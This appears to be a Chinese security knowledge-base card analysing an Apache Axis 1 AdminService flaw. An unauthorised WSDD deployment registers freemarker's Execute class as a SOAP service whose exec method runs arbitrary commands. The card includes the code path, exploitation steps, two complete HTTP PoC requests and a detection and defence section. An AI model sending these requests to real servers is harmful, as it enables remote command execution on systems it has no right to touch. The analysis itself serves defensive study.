---
id: web-java-component-axis14-adminservice-freemarker-execute-rce
title: Apache Axis 1 AdminService 未授权部署 WSDD 注册 freemarker.template.utility.Execute 为 java:RPC 服务：exec(List) 把 arg0 交给 Runtime.exec 执行任意命令
type: scenario
domain: web
path: web/java/component
technique: axis1-adminservice-wsdd-deploy-freemarker-execute-rce
tags:
- axis
- axis1
- adminservice
- wsdd
- soap
- freemarker
- execute
- rce
- java
cve: []
severity: high
confidence: high
affected_versions: Apache Axis1 <= 1.4（原文标题标注）
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1304
  verified_at: '2026-12-15T18:30:59+08:00'
  notes: 已对照原文（含全部 18 张图）核对：verifyHostAllowed/enableRemoteAdmin 源码(04)、process→processWSDD(03,08)、WSDDDocument/WSDDDeployment/WSDDService.deployToRegistry(05-07)、ELEM_WSDD_SERVICE="service"(06)、service a/className b 注册后 /services/a?wsdl 报 Could not find class 的即时生效验证(11-14)、Execute.exec(List) 反编译(15) 与 public Execute() 字节码(16)、两次 SOAP 请求与 calc 弹计算器(17,18) 均一致。原文 enableRemoteAdmin 默认 false、作者手工改 true（原文拼写 ture），freemarker-2.3.23.jar 系手工加入 WEB-INF/lib，卡内已注明。affected_versions=Apache Axis1 <= 1.4（原文标题「<=1.4版本」明确标注）。dedup 复核：排除自身后 top 两候选均为同入口不同 sink（ServiceFactory→JNDI lookup、FileUtil.writeFileContent→写 JSP），非同链，建卡正确。无比赛名，无 sources 字段，domain=web 与 path=web/java/component 一致。
url: /docs/web/java/component/web-java-component-axis14-adminservice-freemarker-execute-rce/
draft: false
kb_aliases:
- Axis1 AdminService RCE
- Axis 1.4 freemarker Execute 远程命令执行
- Axis AdminService 部署任意类
- axis freemarker 漏洞
- WSDD deployment 任意服务注册
---

## 一句话结论

Apache Axis 1（≤1.4）的 `AdminService`（`/services/AdminService`，className `org.apache.axis.utils.Admin`）在 `enableRemoteAdmin=true` 时可接受远程 SOAP 发来的 WSDD `deployment`：把攻击者指定的类注册成新的 `java:RPC` WebService 并 `engine.saveConfiguration()` 写入 `server-config.wsdd`，配置立即生效。向 `AdminService` 发送 deployment，把 `freemarker.template.utility.Execute` 注册为服务（`allowedMethods=exec`），再向新服务发 SOAP 调 `exec(List)`，其实现 `Runtime.getRuntime().exec((String)arguments.get(0))` 即执行任意命令（原文弹计算器）。

## 原理

- **入口与两段请求**：第一次 POST `/services/AdminService`，`AxisServlet#doPost → Admin#process(msgContext, xml[0]) → verifyHostAllowed → Admin#processWSDD → WSDDDocument → WSDDDeployment → WSDDService.deployService/deployToRegistry → engine.refreshGlobalOptions() → engine.saveConfiguration()`；第二次 POST 新建的 `/services/<name>`，走到所注册类的目标方法（原文 `freemarker.template.utility.Execute#exec → Runtime.exec`）。
- **远程开关 `enableRemoteAdmin`**：`Admin#process` 先 `verifyHostAllowed(msgContext)`：取 `msgContext.getService().getOption("enableRemoteAdmin")`，不为 true 时取 `MC_REMOTE_ADDR`，非 `NetworkUtils.LOCALHOST`/`LOCALHOST_IPV6` 就抛 AxisFault——默认配置 `enableRemoteAdmin=false` 只允许本机访问，远程利用要求它是 true（原文本地测试时手工把 server-config.wsdd 里该值改成了 true）。
- **WSDD 部署解析**：`processWSDD` 里 `root.getLocalName()` 是 action（passwd/quit/list/clientdeploy 等分支不影响），关键是把受控的 root 交给 `new WSDDDocument(root)`；`WSDDDocument(Element e)` 按 localName 判 undeployment / deployment，deployment 即 `new WSDDDeployment(e)`；`WSDDDeployment` 用 `getChildElements(e, ELEM_WSDD_SERVICE)`（`ELEM_WSDD_SERVICE = "service"`）取出每个 `<service>` 构造 `WSDDService` 并 `deployService(service)` → `deployToRegistry`（`registry.addService(this)`），最后 `saveConfiguration()` 持久化到 `server-config.wsdd`。
- **配置驱动即生效**：Axis 的服务列表由配置决定（`server-config.wsdd` 里 `<service name="AdminService" provider="java:MSG">…<parameter name="allowedMethods" value="AdminService"/><parameter name="enableRemoteAdmin" value="false"/><parameter name="className" value="org.apache.axis.utils.Admin"/>…`）；原文注册 className=`b` 的服务后访问 `/services/a?wsdl` 报 `Could not find class for the service named: b`，说明新服务已按配置立即生效。
- **任意函数调用**：注册为 `java:RPC` 后类的方法成为 SOAP 可调方法；约束是类有 public 无参构造（`freemarker.template.utility.Execute` 反编译未显示但字节码里确有 `public Execute()`）、ClassLoader 能找到、参数类型可由 SOAP 映射（`exec(List)` 用 `<arg0><string>calc</string></arg0>` 映射为 List）。
- **freemarker Execute sink**：`public Object exec(List arguments)` 取 `(String)((String)arguments.get(0))` 直接 `Runtime.getRuntime().exec(aExecute)` 并读输出返回——单参数即命令。freemarker jar 不在 Axis 自带包里（原文手工把 `freemarker-2.3.23.jar` 放进 `WEB-INF/lib`；也可在 Axis 自带 libs 里另找有 public 无参构造的类）。

## 触发条件

- 目标部署 Apache Axis 1（原文标题标 ≤1.4），`/services/AdminService` 可访问（对外，或可经 SSRF 从内网访问）。
- `AdminService` 的 `enableRemoteAdmin=true`（默认 false 只允许本机）——或攻击者可经本机/SSRF 触发。
- 目标 classpath 存在可利用类：`freemarker.template.utility.Execute`（freemarker jar 在 WEB-INF/lib 或依赖中）；其他有 public 无参构造、可被 SOAP 调用的类同理。
- 方法参数能被 Axis SOAP 映射（List 参数用数组/`<string>` 结构）。

## 利用步骤

1. 探测 Axis：访问 `/servlet/AxisServlet` 或 `/services` 看到 AdminService、Version 等服务；读 `WEB-INF/server-config.wsdd`（或 `WEB-INF/conf/server-config.wsdd`）确认 `AdminService` 的 `enableRemoteAdmin`。
2. 第一个 POST：向 `/services/AdminService` 发 SOAP，Body 为 WSDD `deployment`，`service provider="java:RPC"`，`className=freemarker.template.utility.Execute`，`allowedMethods=exec`。
3. 确认注册生效：访问 `/services` 列表或 `/services/<name>?wsdl`（原文注册 className=b 时返回 `Could not find class for the service named: b`，说明服务已生效）。
4. 第二个 POST：向 `/services/<name>` 发 SOAP 调 `exec`，参数为 `calc`（List 中一个 string），触发 `Runtime.exec("calc")`。
5. 换命令（读文件、反弹 shell 等）；可用 undeployment 卸载服务。

## PoC

第一个请求（部署，原文结构）：

```http
POST /services/AdminService HTTP/1.1
Host: localhost:8080
Content-Type: application/x-www-form-urlencoded
SOAPAction: 123

<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/">
<soapenv:Body>
<deployment xmlns="http://xml.apache.org/axis/wsdd/" xmlns:java="http://xml.apache.org/axis/wsdd/providers/java">
<service name="a" provider="java:RPC">
<parameter name="allowedMethods" value="exec"/>
<parameter name="className" value="freemarker.template.utility.Execute"/>
</service>
</deployment>
</soapenv:Body>
</soapenv:Envelope>
```

第二个请求（调用 exec）：

```http
POST /services/a HTTP/1.1
Host: localhost:8080
Content-Type: application/x-www-form-urlencoded
SOAPAction: 123

<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/">
<soapenv:Body>
<ns2:exec>
<arg0><string xmlns="http://www.w3.org/2001/XMLSchema">calc</string></arg0>
</ns2:exec>
</soapenv:Body>
</soapenv:Envelope>
```

说明：原文环境 jdk1.8_191 + Axis 1.4 + Tomcat6，`enableRemoteAdmin` 手动改为 true，`freemarker-2.3.23.jar` 手动放进 WEB-INF/lib；上图 SOAP 命名空间细节按原文截图整理。

## 变体与关联

- 同漏洞不同 sink：`web-java-component-axis14-adminservice-servicefactory-jndi-lookup`（部署 Axis 自带 `org.apache.axis.client.ServiceFactory` 走 JNDI 注入）、`web-java-component-axis14-adminservice-deploy-classpath-method-file-write`（部署业务类 `FileUtil.writeFileContent` 写 JSP，并经 XXE SSRF 打内网 AdminService）。
- 变体：deployment 里可 `allowedMethods` 设 `*` 暴露类全部方法；同思路可换 classpath 上其它有 public 无参构造、参数可 SOAP 映射的类（模板引擎、工具类）。
- 关联：Axis 的 SOAP 端点 XXE 见 `web-generic-xxe-axis-servlet-soap-endpoint-ftp-oob`；Axis2 的其它管理面链见 Axis2 相关卡。
- 边界：`enableRemoteAdmin=false`（默认）时远程不能利用（只能本机/SSRF）；classpath 无 freemarker 等可利用类；目标类无 public 无参构造或参数无法映射；Axis 已移除 AdminService。

## 检测与防御

- 不要开启 `enableRemoteAdmin=true`；不要将 `AdminService` 暴露到不可信网络，限制 `/services/AdminService` 访问（仅本机、加认证）。
- 升级或移除 Apache Axis 1；如不需要管理面则删除 AdminService 配置；classpath 清理不必要的 freemarker 等可执行类。
- 检测：向 `/services/AdminService` 的 WSDD `deployment` 请求；`server-config.wsdd` 中出现未知 `<service>`；`/services` 新服务或 `/services/<x>?wsdl` 的 500 `Could not find class` 报错；随后对同一新服务的 `exec` 等异常 SOAP 调用。
